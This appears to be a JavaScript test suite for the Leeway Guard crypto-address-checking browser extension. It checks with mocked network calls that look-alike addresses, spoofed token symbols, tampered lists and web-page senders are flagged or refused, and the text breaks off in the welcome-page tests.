import './webcrypto.mjs';
// Leeway Guard popup and first run (WP-3), offline: the unmodified background.js, popup.js and welcome.js run against a
// tiny DOM built from the real popup.html / welcome.html (test/fake-dom.mjs), a fake extension API and a mocked fetch
// that counts every request. No browser, no network.
//   1. lib/check-input.js is the Mini App's check-input.mjs byte for byte below the vendor note (git blob id)
//   2. "Check an address" (lib/address-check.js) with a mocked RPC and GoPlus: lists, look-alike, payment links, code
//      (wallet / contract / EIP-7702), reputation, network failure, chains Guard does not read
//   3. the popup: no request at all until Check is pressed, then the check runs in the background; status, lists,
//      memory, links, the tools slot, the version line
//   4. the check message answers Guard's own pages only, never a content script
//   5. the welcome page opens once on install, never on an update; its content and links
//   6. the survey card is shown until dismissed once; the "What's new" line once per version
//   7. packaging: pack.mjs ships the welcome page and the fonts, and the pages load nothing remote
// Usage: node test/popup.test.mjs
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { parseDocument } from './fake-dom.mjs';

const ext = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
let failed = 0, passed = 0;
const check = (name, cond, extra = '') => { console.log(`${cond ? '✓' : '✕'} ${name}${!cond && extra ? `  · ${extra}` : ''}`); if (cond) passed++; else failed++; };
const lc = (s) => String(s).toLowerCase();

const SANCTIONED = '0x0330070fd38ec3bb94f58fa55d40368271e9e54a';
const EOA = '0x1111111111111111111111111111111111111111';
const CONTRACT = '0x3333333333333333333333333333333333333333';
const DELEGATED = '0x5555555555555555555555555555555555555555';
const DELEGATE = '0x63c0c19a282a1b52b07dd5a65b58948a07dae32b'; // MetaMask's stateless delegator (lib/eip7702-core.js KNOWN_DELEGATES)
const FLAGGED = '0x6666666666666666666666666666666666666666';
const UNKNOWN_TOKEN = '0x7777777777777777777777777777777777777777';
const USED = '0x1a2b000000000000000000000000000000009f0e';
const TWIN = '0x1a2bffffffffffffffffffffffffffffffff9f0e'; // same first 4 and last 4 hex characters as USED
const SUFFIX = '0x9999000000000000000000000000000000009f0e'; // same last 4 only
const USDC_BASE = '0x833589fcd6edb6e08f4c7c32d4f71b54bda02913';
const FAKE_TOKEN = '0x8888888888888888888888888888888888888888'; // an ERC-20 Leeway does not know that calls itself "USDC"
const HONEY_TOKEN = '0x8989898989898989898989898989898989898989'; // a token GoPlus calls a honeypot
// ABI-encoded string and uint answers for symbol() / decimals()
const abiString = (t) => { const b = Buffer.from(t, 'utf8'); return '0x' + (32).toString(16).padStart(64, '0') + b.length.toString(16).padStart(64, '0') + b.toString('hex').padEnd(Math.ceil(b.length / 32) * 64, '0'); };
const abiUint = (n) => '0x' + n.toString(16).padStart(64, '0');

/* ---------------- mocked network: every request counted ---------------- */
const requests = [];
let netDown = false;
let goplus = null; // a GoPlus answer body that replaces every GoPlus answer (error answers: code 4029 and the like)
const json = (body, status = 200) => new Response(JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } });
globalThis.fetch = async (url, init = {}) => {
  const u = String(url);
  requests.push(u);
  if (netDown) throw new TypeError('Failed to fetch');
  if (goplus && u.includes('gopluslabs.io')) return json(goplus);
  if (u.includes('gopluslabs.io/api/v1/token_security/') && lc(u).includes(HONEY_TOKEN)) return json({ code: 1, result: { [HONEY_TOKEN]: { token_symbol: 'HNY\u202e', is_honeypot: '1', is_open_source: '1' } } });
  if (u.includes('gopluslabs.io/api/v1/address_security/')) {
    const a = lc(u.split('/').pop());
    return json({ code: 1, result: a === FLAGGED ? { phishing_activities: '1', stealing_attack: '1', contract_address: '0' } : { phishing_activities: '0', contract_address: '0' } });
  }
  if (u.includes('gopluslabs.io')) return json({ code: 1, result: {} });
  if (!u.includes('publicnode.com')) return json({});
  const { method, params } = JSON.parse(init.body);
  if (method === 'eth_getCode') {
    const a = lc(params[0]);
    return json({ jsonrpc: '2.0', id: 1, result: a === CONTRACT || a === USDC_BASE ? '0x6080604052' : a === DELEGATED ? `0xef0100${DELEGATE.slice(2)}` : '0x' });
  }
  if (method === 'eth_call') {
    const to = lc(params[0].to), sel = String(params[0].data).slice(0, 10);
    if (to === FAKE_TOKEN || to === HONEY_TOKEN) return json({ jsonrpc: '2.0', id: 1, result: sel === '0x95d89b41' ? abiString(to === FAKE_TOKEN ? 'US\u202eDC\u200b' : 'HNY') : abiUint(6) });
    return json({ jsonrpc: '2.0', id: 1, result: '0x' }); // no decimals(): not an ERC-20
  }
  return json({ jsonrpc: '2.0', id: 1, result: '0x' });
};

/* ---------------- fake extension API ---------------- */
const BASE_URL = 'chrome-extension://guardtest/';
const store = {};
let onMessage;
const installed = [];
const created = [];
let manifestVersion = JSON.parse(fs.readFileSync(path.join(ext, 'manifest.json'), 'utf8')).version;
let activeTab = { url: 'https://app.example/swap' };
const POPUP_SENDER = { id: 'guardtest', url: `${BASE_URL}popup.html` };
globalThis.chrome = {
  storage: { local: {
    get: async (keys) => { const ks = keys == null ? Object.keys(store) : Array.isArray(keys) ? keys : [keys]; return Object.fromEntries(ks.filter((k) => k in store).map((k) => [k, structuredClone(store[k])])); },
    set: async (o) => { Object.assign(store, structuredClone(o)); },
    remove: async (k) => { for (const x of [k].flat()) delete store[x]; },
  } },
  runtime: {
    id: 'guardtest', // WP-1's fromExtensionPage: sender.id must be this extension's id
    onMessage: { addListener: (f) => { onMessage = f; } },
    onInstalled: { addListener: (f) => { installed.push(f); } },
    onStartup: { addListener: () => {} },
    getURL: (p) => `${BASE_URL}${p}`,
    getManifest: () => ({ version: manifestVersion }),
    sendMessage: (msg) => new Promise((res) => onMessage(msg, POPUP_SENDER, res)),
  },
  contextMenus: { onClicked: { addListener: () => {} }, removeAll: async () => {}, create: () => {} },
  tabs: { sendMessage: async () => {}, create: async (o) => { created.push(o); return { id: created.length }; }, query: async () => [activeTab] },
};
await import('../background.js');
const send = (msg, sender = POPUP_SENDER) => new Promise((res) => onMessage(msg, sender, res));
check('loading the background makes no request', requests.length === 0, requests.join(' '));

/* ---------------- 1. vendored parser ---------------- */
console.log('1. lib/check-input.js');
{
  const text = fs.readFileSync(path.join(ext, 'lib', 'check-input.js'), 'utf8').replace(/\r\n/g, '\n');
  const mark = '// (end of the vendor note)\n';
  const body = text.includes(mark) ? text.slice(text.indexOf(mark) + mark.length) : '';
  const blob = crypto.createHash('sha1').update(`blob ${Buffer.byteLength(body)}\0`).update(body).digest('hex');
  check('below the vendor note it is community/crew/lib/miniapp/check-input.mjs (git blob bb17c81c, origin/main @ 111e1696)', blob === 'bb17c81c05df3ce29c6653ed45bb636a63f8fec3', blob);
  const original = path.join(ext, '..', 'community', 'crew', 'lib', 'miniapp', 'check-input.mjs');
  if (fs.existsSync(original)) check('and byte for byte the copy in this tree', fs.readFileSync(original, 'utf8').replace(/\r\n/g, '\n') === body);
  check('it imports nothing (the popup loads it)', !/^\s*import\s/m.test(body));
}

/* ---------------- 2. check an address ---------------- */
console.log('2. lib/address-check.js');
const { checkAddress, PROBE_CHAINS } = await import('../lib/address-check.js');
const { hint } = await import('../lib/check-hint.js');
const { ctx } = await import('../lib/chains.js');
const row = (r, key) => r.rows?.find((x) => x.key === key);
{
  const before = requests.length;
  const hints = [EOA, `base:${EOA}`, `eip155:8453:${EOA}`, `ethereum:${USDC_BASE}@8453/transfer?address=${EOA}&uint256=1500000`, 'https://api.example/paid', 'send to 0x1111111111111111111111111111111111111111 pls', 'hello', ''].map(hint);
  check('the typing hint is offline: no request for 8 inputs', requests.length === before);
  check('hint: address / chain-named / CAIP-10', /^Address 0x1111…1111 · press Check$/.test(hints[0].text) && /on Base/.test(hints[1].text) && /on Base/.test(hints[2].text), JSON.stringify(hints.slice(0, 3)));
  check('hint: an EIP-681 link names chain, recipient and token', /Payment link \(EIP-681\) on Base · to 0x1111…1111 · token 0x8335…2913/.test(hints[3].text), hints[3].text);
  check('hint: a URL points to the Mini App; text around an address asks for the address only; junk is named', /Mini App/.test(hints[4].text) && hints[5].tone === 'warn' && /only the address/.test(hints[5].text) && hints[6].tone === 'warn' && hints[7].text === '', JSON.stringify(hints.slice(4)));
}
{
  const r = await checkAddress(ctx, SANCTIONED);
  const lists = row(r, 'lists');
  check('a sanctioned address → red, "Flagged: do not send", the list name and date in the row', r.ok && r.tone === 'bad' && r.title === 'Flagged: do not send' && lists?.tone === 'bad' && /OFAC SDN list \(dated 2026-12-18\)/.test(lists.text), JSON.stringify(r));
  check('… and the summary says what it means without repeating the row', /^This address is on the OFAC SDN list: sending to it, approving it or signing for it is a hard no\.$/.test(r.summary), r.summary);
}
{
  const r = await checkAddress(ctx, `ethereum:${USDC_BASE}@8453/transfer?address=${EOA}&uint256=1500000`);
  const pay = row(r, 'payment');
  check('an EIP-681 USDC transfer on Base resolves recipient, token and amount: "Pay 1.5 USDC to 0x1111…1111 on Base"', r.ok && r.input.address === EOA && r.input.token === USDC_BASE && /^Pay 1\.5 USDC to 0x1111…1111 on Base \(token USDC 0x8335…2913, a token Leeway knows\)\.$/.test(pay?.text), pay?.text);
  check('… the recipient is checked (plain wallet on Base only, no reports), not the token', /plain wallet \(no contract code\) on Base\.$/.test(row(r, 'type')?.text) && row(r, 'reputation')?.tone === 'good' && r.title === 'No flags found', JSON.stringify(r.rows));
  check('… it never says "safe"', !/\bsafe\b/i.test(JSON.stringify(r)));
}
{
  const r = await checkAddress(ctx, `ethereum:${EOA}@8453?value=2.5e16`);
  check('a native EIP-681 payment: "Pay 0.025 ETH to 0x1111…1111 on Base"', /^Pay 0\.025 ETH to 0x1111…1111 on Base\.$/.test(row(r, 'payment')?.text), row(r, 'payment')?.text);
  const r2 = await checkAddress(ctx, `ethereum:${UNKNOWN_TOKEN}@8453/transfer?address=${EOA}&uint256=5`);
  check('a link whose token is not an ERC-20 Guard can read → Review carefully, saying so', r2.tone === 'warn' && row(r2, 'payment')?.tone === 'warn' && /could not read 0x7777…7777 as an ERC-20 token on Base/.test(row(r2, 'payment').text), JSON.stringify(row(r2, 'payment')));
}
{
  const memory = [{ address: USED, lastUsed: 1, count: 3 }];
  const twin = await checkAddress(ctx, TWIN, { memory });
  check('a look-alike of an address used through Guard → red, naming both; the summary names address poisoning', /address-poisoning/.test(twin.summary) && twin.tone === 'bad' && row(twin, 'lookalike')?.tone === 'bad' && /^Look-alike address: .* looks like .* you used before, but it is a different address\.$/.test(row(twin, 'lookalike').text), JSON.stringify(row(twin, 'lookalike')));
  const suf = await checkAddress(ctx, SUFFIX, { memory });
  check('the same last 4 characters only → Review carefully', suf.tone === 'warn' && row(suf, 'lookalike')?.tone === 'warn', JSON.stringify(row(suf, 'lookalike')));
  const known = await checkAddress(ctx, USED, { memory });
  check('an address used before → named with its count', /You have used 0x1a2b…9f0e 3 times before/.test(row(known, 'lookalike')?.text), row(known, 'lookalike')?.text);
  const cold = await checkAddress(ctx, EOA, { memory: [] });
  check('no remembered addresses yet → says the check starts once requests are continued (not a pass)', row(cold, 'lookalike')?.tone === 'neutral' && /remembers no addresses yet/.test(row(cold, 'lookalike').text));
}
{
  const r = await checkAddress(ctx, CONTRACT);
  check(`an address with code → "a contract on Ethereum and Base" (no chain named: probes ${PROBE_CHAINS.join(', ')})`, /^A contract on Ethereum and Base\.$/.test(row(r, 'type')?.text), row(r, 'type')?.text);
  const d = await checkAddress(ctx, `base:${DELEGATED}`);
  check('an EIP-7702 delegated wallet → Review carefully, naming the delegate', d.tone === 'warn' && /delegated with EIP-7702 on Base: its calls run the code of 0x63c0…e32b \(MetaMask/.test(row(d, 'type')?.text), row(d, 'type')?.text);
  const f = await checkAddress(ctx, FLAGGED);
  check('GoPlus reports → red with the report names', f.tone === 'bad' && /GoPlus reports: phishing activities, stealing attack\./.test(row(f, 'reputation')?.text), row(f, 'reputation')?.text);
}
{
  const before = requests.length;
  const r = await checkAddress(ctx, `eip155:100:${EOA}`);
  check('a chain Guard does not read (Gnosis) → no code request for it, said in the row', /Guard does not read Gnosis/.test(row(r, 'type')?.text) && !requests.slice(before).some((u) => u.includes('publicnode')), row(r, 'type')?.text);
}
{
  netDown = true;
  const r = await checkAddress(ctx, EOA, { memory: [{ address: USED, lastUsed: 1, count: 1 }] });
  netDown = false;
  check('network down: "Partly checked", neutral, never "No flags found"', r.ok && r.title === 'Partly checked' && r.tone === 'neutral' && /could not be reached/.test(row(r, 'reputation')?.text) && /did not answer/.test(row(r, 'type')?.text), JSON.stringify(r));
  netDown = true;
  const s = await checkAddress(ctx, SANCTIONED);
  netDown = false;
  check('network down: a sanctioned address is still red (the lists are local)', s.tone === 'bad' && row(s, 'lists')?.tone === 'bad');
}
{
  const u = await checkAddress(ctx, 'https://api.example/paid');
  const j = await checkAddress(ctx, 'not an address');
  check('a URL or junk → no check, a plain sentence (the URL points to the Mini App)', u.ok === false && /Mini App/.test(u.error) && j.ok === false && /Not an address/.test(j.error));
}

/* ---------------- 2b. review fixes: GoPlus errors, chains Guard cannot read, link values, unknown tokens ---------------- */
console.log('2b. GoPlus errors and partial checks');
{
  const { addressSecurity, tokenSecurity } = await import('../lib/chains.js');
  const throws = async (f) => { try { await f(); return false; } catch { return true; } };
  for (const [name, body] of [['code 4029, result null', { code: 4029, message: 'too many requests', result: null }], ['code 4029, result {}', { code: 4029, message: 'too many requests', result: {} }], ['code 1, result null', { code: 1, result: null }], ['a non-object body', 'rate limited'], ['an array result', { code: 1, result: [] }]]) {
    goplus = body;
    check(`GoPlus 200 with ${name}: addressSecurity and tokenSecurity throw (never "not flagged")`, await throws(() => addressSecurity(EOA)) && await throws(() => tokenSecurity('base', EOA)));
    const r = await checkAddress(ctx, EOA);
    check(`… and Check says "Partly checked", reputation unavailable (${name})`, r.title === 'Partly checked' && r.tone === 'neutral' && row(r, 'reputation')?.tone === 'neutral' && /could not be reached or answered with an error/.test(row(r, 'reputation').text) && r.network.errors.includes('goplus'), JSON.stringify([r.title, row(r, 'reputation')]));
  }
  goplus = { code: 1, result: {} };
  check('GoPlus code 1 with no data: addressSecurity → {}, tokenSecurity → null', JSON.stringify(await addressSecurity(EOA)) === '{}' && (await tokenSecurity('base', EOA)) === null);
  goplus = null;
}
{
  const hyper = await checkAddress(ctx, `eip155:999:${EOA}`);
  check('eip155:999 is read as HyperEVM (a chain Guard reads); its RPC failing → "Partly checked", never "No flags found"', hyper.input.chain === 'hyperevm' && hyper.title === 'Partly checked' && /HyperEVM did not answer/.test(row(hyper, 'type')?.text), JSON.stringify([hyper.title, row(hyper, 'type')]));
  // R2-N2: the chain names Guard reads but the vendored parser does not know
  for (const [name, chain, id, label] of [['hyperevm', 'hyperevm', 999, 'HyperEVM'], ['HyperEVM', 'hyperevm', 999, 'HyperEVM'], ['elysium', 'elysium', 99901, 'Elysium']]) {
    const r = await checkAddress(ctx, `${name}:${EOA}`);
    const hn = hint(` ${name}:${EOA} `);
    check(`"${name}:0x…" is accepted as ${label} (chain ${id}), in the hint and in Check`, r.ok && r.input.chain === chain && r.input.chainId === id && r.input.address === EOA && new RegExp(`on ${label}`).test(hn.text) && hn.tone !== 'warn', JSON.stringify([r.input, hn]));
  }
  check('… an unknown prefix is still refused as text around an address', !(await checkAddress(ctx, `nochain:${EOA}`)).ok);
  for (const t of [`eip155:4663:${EOA}`, `ethereum:${EOA}@0?value=1`, `eip155:100:${EOA}`]) {
    const r = await checkAddress(ctx, t);
    check(`a chain with no RPC in Guard (${t.slice(0, 16)}…) → "Partly checked", saying the code was not checked`, r.title === 'Partly checked' && r.tone === 'neutral' && /was not checked/.test(r.summary), JSON.stringify([r.title, r.summary]));
  }
}
{
  const r = await checkAddress(ctx, `ethereum:${FAKE_TOKEN}@8453/transfer?address=${EOA}&uint256=1000000&value=5e18`);
  const v = row(r, 'value');
  check('a transfer link with value= shows the native amount going to the token contract, as Review carefully (and the summary leads with it)', r.tone === 'warn' && v?.tone === 'warn' && r.summary === v.brief && /^The link also sends 5 ETH to the token contract 0x8888…8888, not to the recipient\./.test(v.text), JSON.stringify(v));
  const pay = row(r, 'payment');
  check('an unknown token: "calls itself "USDC"", not a token Leeway knows, symbol self-declared, Review tone; bidi and zero-width removed', pay?.tone === 'warn' && /^Pay 1 "USDC" to 0x1111…1111 on Base \(token 0x8888…8888, which calls itself "USDC": not a token Leeway knows, and the symbol is self-declared\)\.$/.test(pay.text) && !/[\u200b\u202e]/.test(JSON.stringify(r)), pay?.text);
  check('… and GoPlus is asked about the token itself (no data: said so)', /GoPlus has no data for the token 0x8888…8888/.test(row(r, 'token')?.text) && requests.some((u) => u.includes(`token_security/8453?contract_addresses=${FAKE_TOKEN}`)));
  const h = await checkAddress(ctx, `ethereum:${HONEY_TOKEN}@8453/transfer?address=${EOA}&uint256=1`);
  check('a token GoPlus calls a honeypot → red, with the flag', h.tone === 'bad' && row(h, 'token')?.tone === 'bad' && /honeypot/.test(row(h, 'token').text), JSON.stringify(row(h, 'token')));
  const curated = await checkAddress(ctx, `ethereum:${USDC_BASE}@8453/transfer?address=${EOA}&uint256=1500000`);
  check('a curated token is not looked up on GoPlus, and has no Token row', !row(curated, 'token') && curated.title === 'No flags found');
  const hex = await checkAddress(ctx, `ethereum:${EOA}@8453?value=0xde0b6b3a7640000`);
  const huge = await checkAddress(ctx, `ethereum:${EOA}@8453?value=${'9'.repeat(78)}`);
  const frag = await checkAddress(ctx, `ethereum:${USDC_BASE}@8453/transfer?address=${EOA}&uint256=-1`);
  check('an amount that is present but unreadable (hex, above uint256, negative) says so, as Review', [hex, huge, frag].every((x) => /an amount Guard could not read/.test(row(x, 'payment')?.text) && row(x, 'payment').tone === 'warn'), JSON.stringify([hex, huge, frag].map((x) => row(x, 'payment')?.text)));
  const tiny = await checkAddress(ctx, `ethereum:${EOA}@8453?value=1`);
  check('1 wei is shown exactly (0.000000000000000001 ETH), not rounded to 0', /Pay 0\.000000000000000001 ETH/.test(row(tiny, 'payment')?.text), row(tiny, 'payment')?.text);
}

/* ---------------- 3. the popup ---------------- */
console.log('3. popup');
const POPUP_HTML = fs.readFileSync(path.join(ext, 'popup.html'), 'utf8');
let run = 0;
async function openPopup() {
  globalThis.document = parseDocument(POPUP_HTML);
  const mod = await import(`${pathToFileURL(path.join(ext, 'popup.js')).href}?run=${++run}`);
  await mod.ready;
  return globalThis.document;
}
const $ = (id) => globalThis.document.getElementById(id);
{
  store.recipients = [{ address: USED, lastUsed: 1, count: 2 }];
  store.history = [{ at: Date.now() - 5000, site: 'https://app.example', verdict: 'DO_NOT_SIGN', method: 'approve(address,uint256)' }];
  store.stats = { checked: 3, warned: 1, blocked: 1, failed: 0 };
  const before = requests.length;
  await openPopup();
  check('opening the popup makes no request', requests.length === before, requests.slice(before).join(' '));
  check('status: "Checking every site", the lists line from listStatus (name, count, date)', $('statusText').textContent === 'Checking every site' && /^OFAC SDN · 127 addresses · dated 2026-12-18/.test($('listsText').textContent), `${$('statusText').textContent} | ${$('listsText').textContent}`);
  check('memory line keeps its text (e2e reads it): "Remembered addresses: 1"', $('memText').textContent === 'Remembered addresses: 1');
  check('the version line comes from the manifest (no hard-coded fallback version)', $('version').textContent === `v${manifestVersion} · local · no account` && !/v\d/.test(parseDocument(POPUP_HTML).getElementById('version').textContent));
  check('counters and the last check render', $('checked').textContent === '3' && $('history').children.length === 1 && /Do not sign/.test($('history').textContent));
  check('the tools slot exists for later pages and is hidden while empty', $('tools')?.tagName === 'NAV' && $('tools').hidden);
  const links = Object.fromEntries(['linkBot', 'linkApp', 'linkDocs', 'linkWelcome'].map((id) => [id, $(id)?.href]));
  check('links: the bot, the Mini App Check, the docs, the welcome page', links.linkBot === 'https://t.me/LeewayProBot' && links.linkApp === 'https://t.me/LeewayProBot/app?startapp=check' && links.linkDocs === 'https://leeway.icu/docs.html#guard' && links.linkWelcome === 'welcome.html', JSON.stringify(links));
  check('every link to another site opens in a new tab with rel=noopener', globalThis.document.root.all((n) => n.tagName === 'A' && /^https:/.test(n.href)).every((a) => a.getAttribute('target') === '_blank' && /noopener/.test(a.getAttribute('rel') || '')));

  $('checkInput').value = SANCTIONED;
  await $('checkInput').fire('input');
  check('typing an address: the hint names it, still no request', /^Address 0x0330…e54a/.test($('checkHint').textContent) && requests.length === before, $('checkHint').textContent);
  const ev = { defaultPrevented: false };
  await $('check').fire('submit', { preventDefault() { ev.defaultPrevented = true; } });
  check('pressing Check runs the check in the background: requests start only now', requests.length > before && ev.defaultPrevented);
  const res = $('checkResult');
  const bad = res.all((n) => n.tagName === 'LI' && /\bt-bad\b/.test(n.className) && n.getAttribute('data-key') === 'lists')[0];
  check('a sanctioned address in the box → a red row with the list name and date', !res.hidden && /\bt-bad\b/.test(res.className) && bad && /OFAC SDN list \(dated 2026-12-18\)/.test(bad.textContent), res.textContent);
  check('the button is usable again afterwards', !$('checkGo').disabled && $('checkGo').textContent === 'Check');

  $('checkInput').value = `ethereum:${USDC_BASE}@8453/transfer?address=${EOA}&uint256=1500000`;
  await $('check').fire('submit', { preventDefault() {} });
  check('a pasted EIP-681 link → the result names the recipient and the token', /Pay 1\.5 USDC to 0x1111…1111 on Base/.test(res.textContent) && res.all((n) => n.tagName === 'CODE')[0]?.textContent === EOA, res.textContent);

  $('checkInput').value = 'hello';
  await $('check').fire('submit', { preventDefault() {} });
  check('junk → a plain sentence, no crash', /Not an address/.test(res.textContent));
  $('checkInput').value = EOA;
  await $('checkInput').fire('input');
  check('editing the box hides the previous result (it belonged to other text)', res.hidden);

  store.enabled = false;
  await openPopup();
  check('turned off → the status says requests go straight to the wallet', $('status').classList.contains('off') && /^Off/.test($('statusText').textContent));
  store.enabled = true;
  store.paused = ['app.example'];
  await openPopup();
  check('paused on this site → "Paused on app.example"', $('statusText').textContent === 'Paused on app.example' && $('pause').checked);
  delete store.paused;
  check('the lists line names both bundled lists, each with its count and date', /\| Leeway malicious-address list · 703 addresses · dated 2026-12-16$/.test($('listsText').textContent) && !$('lists').classList.contains('is-broken'), $('listsText').textContent);
  const full = await send({ type: 'state' });
  const page = await send({ type: 'state' }, { id: 'guardtest', url: 'https://app.example/swap', tab: { id: 7 } });
  check('the popup gets the full state (history, stats); a content script only on/off and its own site', Array.isArray(full?.history) && full.stats && !('history' in (page || {})) && !('stats' in (page || {})) && 'enabled' in (page || {}), JSON.stringify(page));
}

/* ---------------- 3b. a list that fails its integrity check (B3, N3) ---------------- */
console.log('3b. tampered lists');
{
  // the reviewer's repro, on a scratch copy of lib/: MALICIOUS.count 703 → 702 (and SANCTIONS.count 127 → 126 for OFAC)
  const MAL = '0x09278b36863be4ccd3d0c22d643e8062d7a11377'; // on the malicious list (FBI IC3, Bybit)
  const scratch = fs.mkdtempSync(path.join(process.env.TEMP || process.env.TMPDIR || path.join(ext, '..'), 'guard-tamper-'));
  const tampered = (file, block, from, to) => {
    const dir = path.join(scratch, `${path.basename(file, '.js')}-${to}`);
    fs.cpSync(path.join(ext, 'lib'), path.join(dir, 'lib'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'package.json'), '{ "type": "module" }\n'); // as extension/package.json: Node 18 does not detect ES modules
    const p = path.join(dir, 'lib', file);
    const s = fs.readFileSync(p, 'utf8');
    const at = s.indexOf(`"count": ${from},`, s.indexOf(block));
    if (s.indexOf(block) < 0 || at < 0) throw new Error(`no ${block} count in ${file}`);
    fs.writeFileSync(p, `${s.slice(0, at)}"count": ${to},${s.slice(at + `"count": ${from},`.length)}`);
    return (m) => import(pathToFileURL(path.join(dir, 'lib', m)).href);
  };
  const real = await checkAddress(ctx, MAL);
  check('untouched build: the malicious-list address is flagged, naming the list and its source', real.tone === 'bad' && /on the Leeway malicious-address list \(source: FBI IC3 PSA I-022625-PSA, 2025-02-26\)/.test(row(real, 'lists')?.text), JSON.stringify(row(real, 'lists')));

  const notOn = (r, name) => r.rows.some((x) => x.key === 'lists' && /^Not on /.test(x.text) && x.text.includes(name));
  const reinstall = (r) => r.rows.some((x) => x.key === 'lists' && /failed its integrity check on load/.test(x.text) && /Reinstall Leeway Guard/.test(x.text)
    && /whether this address is on it/.test(x.text) && !/this request/.test(x.text)); // R2-N1: the user pasted an address, not a request
  for (const [file, block, from, to, name, listed] of [
    ['malicious-list.js', 'export const MALICIOUS = {', 703, 702, 'Leeway malicious-address list', MAL],
    ['sanctions-list.js', 'export const SANCTIONS = {', 127, 126, 'OFAC SDN', SANCTIONED],
  ]) {
    const load = tampered(file, block, from, to);
    const t = await load('address-check.js');
    const { listStatus } = await load('screen.js');
    const { ctx: tctx } = await load('chains.js');
    const st = listStatus();
    const broke = st.lists.find((l) => l.ok === false);
    check(`${name} count ${from} → ${to}: listStatus says broken, that list ok: false with the reason`, st.broken === true && broke?.list === name && /count/.test(broke.error || ''), JSON.stringify(broke));
    const onList = await t.checkAddress(tctx, listed);
    const clean = await t.checkAddress(tctx, EOA);
    for (const [what, r] of [['an address that was on it', onList], ['a clean address', clean]]) {
      check(`${name} broken, Check on ${what} → "Partly checked", a Reinstall row, never "Not on ${name}"`,
        r.ok && r.title === 'Partly checked' && r.tone === 'neutral' && reinstall(r) && !notOn(r, name) && /Reinstall Guard\.$/.test(r.summary) && !/No flags found/.test(JSON.stringify(r)), JSON.stringify({ title: r.title, summary: r.summary, rows: r.rows.filter((x) => x.key === 'lists') }));
    }
    const other = name === 'OFAC SDN' ? 'Leeway malicious-address list' : 'OFAC SDN';
    check(`… the list that passed is still used and named: "Not on ${other}"`, notOn(clean, other), JSON.stringify(clean.rows.filter((x) => x.key === 'lists')));

    // N3: the popup's lists line for this status
    const realSend = chrome.runtime.sendMessage;
    chrome.runtime.sendMessage = (msg) => (msg?.type === 'sanctions' ? Promise.resolve(st) : realSend(msg));
    await openPopup();
    chrome.runtime.sendMessage = realSend;
    const line = $('listsText').textContent;
    check(`popup lists line: ${name} · failed its integrity check: not used · reinstall Guard (no count shown for it), marked`, line.includes(`${name} · failed its integrity check: not used · reinstall Guard`) && !line.includes(`${name} · ${from}`) && !line.includes(`${name} · ${to}`) && $('lists').classList.contains('is-broken'), line);
  }
  fs.rmSync(scratch, { recursive: true, force: true });
}

/* ---------------- 4. who may ask ---------------- */
console.log('4. the check message');
{
  const before = requests.length;
  const fromPage = await send({ type: 'check', text: EOA }, { id: 'guardtest', url: 'https://evil.example/', tab: { id: 7 } });
  const noUrl = await send({ type: 'check', text: EOA }, { id: 'guardtest' });
  check('a content script (web page sender) is refused, without a request', fromPage?.error && !fromPage.rows && noUrl?.error && requests.length === before, JSON.stringify(fromPage));
  const welcome = await send({ type: 'check', text: TWIN }, { id: 'guardtest', url: `${BASE_URL}welcome.html`, tab: { id: 8 } });
  check('Guard\'s own page in a tab may ask; the remembered addresses are used', welcome?.ok && row(welcome, 'lookalike')?.tone === 'bad');
}

/* ---------------- 5. first run ---------------- */
console.log('5. welcome page');
{
  check('the background registers an onInstalled listener for the welcome page', installed.length >= 2);
  created.length = 0;
  for (const reason of ['update', 'chrome_update', 'browser_update', 'shared_module_update']) for (const f of installed) await f({ reason, previousVersion: '0.4.2' });
  check('an update (extension or browser) opens nothing', created.length === 0, JSON.stringify(created));
  delete store.welcomeShown;
  for (const f of installed) await f({ reason: 'install' });
  check('a fresh install opens welcome.html once, as an extension page, and stores welcomeShown', created.length === 1 && created[0].url === `${BASE_URL}welcome.html` && typeof store.welcomeShown === 'number', JSON.stringify(created));
  for (const f of installed) await f({ reason: 'install' }); // an unpacked build restarted: Chromium reports "install" again
  for (const f of installed) await f({ reason: 'install' });
  check('restarts that report "install" again (unpacked builds, temporary add-ons) open nothing more', created.length === 1, JSON.stringify(created));
  for (const f of installed) await f({ reason: 'update', previousVersion: '0.4.2' }); // runtime.reload() of an unpacked build
  await send({ type: 'forget-recipients' });
  for (const f of installed) await f({ reason: 'install' });
  check('a reload or update, and Clear in the popup, do not bring it back', created.length === 1 && 'welcomeShown' in store);
  delete store.welcomeShown; // a real reinstall starts with empty storage
  for (const f of installed) await f({ reason: 'install' });
  check('a reinstall (empty storage) shows it again, once', created.length === 2);

  const html = fs.readFileSync(path.join(ext, 'welcome.html'), 'utf8');
  const doc = parseDocument(html);
  const text = doc.root.textContent.replace(/\s+/g, ' ');
  check('it says what Guard does and never does: no account, never signs, no tracking, checks run here', ['What Guard does', 'What Guard never does', 'No account', 'Never signs or sends', 'No tracking', 'Checks run here'].every((s) => text.includes(s)));
  check('the privacy text names every endpoint Guard contacts (PublicNode, Hyperliquid, Kinetiq, GoPlus, DefiLlama, CoinGecko, leeway.icu) and never says "No Leeway server"', ['PublicNode', 'Hyperliquid', 'Kinetiq', 'GoPlus', 'DefiLlama', 'CoinGecko', 'leeway.icu'].every((s) => text.includes(s)) && !/No Leeway server/i.test(text));
  check('the example cards are captioned honestly: "Looks safe" is a label, not a guarantee', /"Looks safe" is the label Guard shows when none of its checks found a problem: it is not a guarantee/.test(doc.getElementById('cardsNote')?.textContent || ''));
  const hrefs = doc.root.all((n) => n.tagName === 'A').map((a) => a.href);
  check('"Try it live" links the WP-4 demo page (leeway.icu/guard/try/) and Sign or Don\'t; no link to try.html', doc.getElementById('tryLive')?.href === 'https://leeway.icu/guard/try/' && hrefs.filter((h) => h === 'https://leeway.icu/guard/try/').length === 2 && hrefs.includes('https://leeway.icu/sign-or-dont.html') && !/try\.html/.test(html));
  // every leeway.icu link in the extension pages maps to a file the site serves (WP-4 adds site/guard/try/index.html)
  const siteDir = path.join(ext, '..', 'site');
  const pageLinks = [html, POPUP_HTML].flatMap((x) => [...x.matchAll(/href="https:\/\/leeway\.icu\/([^"#?]*)/g)].map((m) => m[1]));
  const served = (p) => fs.existsSync(path.join(siteDir, p.endsWith('/') || !p ? `${p}index.html` : p));
  const pending = pageLinks.filter((p) => !served(p));
  check(`every leeway.icu link maps to a file under site/ (${[...new Set(pageLinks)].join(', ')})`, pending.every((p) => p === 'guard/try/'), pending.join(', '));
